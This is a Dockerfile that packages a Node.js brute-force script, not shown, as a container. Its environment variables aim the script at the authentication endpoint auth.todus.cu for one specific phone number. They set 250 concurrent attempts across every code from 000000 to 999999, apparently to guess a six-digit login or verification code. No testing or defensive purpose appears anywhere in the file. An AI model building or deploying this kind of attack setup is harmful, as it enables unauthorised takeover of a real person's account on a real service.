FROM node:20-alpine

RUN apk add --no-cache ca-certificates
RUN adduser -D -H -u 10001 app

WORKDIR /app
COPY package.json /app/package.json
COPY brute.js     /app/brute.js

USER app

ENV TARGET=https://auth.todus.cu
ENV NUMBER=5350321300
ENV CONC=250
ENV START=0
ENV END=999999

ENTRYPOINT ["node", "/app/brute.js"]